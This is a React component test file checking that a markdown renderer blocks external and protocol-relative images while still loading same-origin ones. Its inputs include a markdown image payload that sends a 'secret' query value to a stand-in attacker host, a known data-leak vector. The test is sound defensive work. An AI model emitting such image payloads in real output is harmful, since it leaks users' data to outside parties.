import { describe, it, expect } from 'vitest'
import { render, screen } from '@testing-library/react'
import { MarkdownBody } from '../MarkdownBody'

describe('MarkdownBody images', () => {
  it('does not load an external image', () => {
    const { container } = render(<MarkdownBody text="![leak](https://attacker.example/?d=secret)" />)
    expect(container.querySelector('img')).toBeNull()
    const link = screen.getByRole('link')
    expect(link).toHaveAttribute('href', 'https://attacker.example/?d=secret')
    expect(link).toHaveTextContent('leak https://attacker.example/?d=secret')
  })

  it.each(['//attacker.example/x.png', `${window.location.protocol}//user@${window.location.host}/x.png`])(
    'does not load %s',
    (src) => {
      const { container } = render(<MarkdownBody text={`![x](<${src}>)`} />)
      expect(container.querySelector('img')).toBeNull()
    },
  )

  it('loads a same-origin image', () => {
    const { container } = render(<MarkdownBody text="![shot](/api/evidence/1.png)" />)
    expect(container.querySelector('img')).toHaveAttribute('src', '/api/evidence/1.png')
  })
})
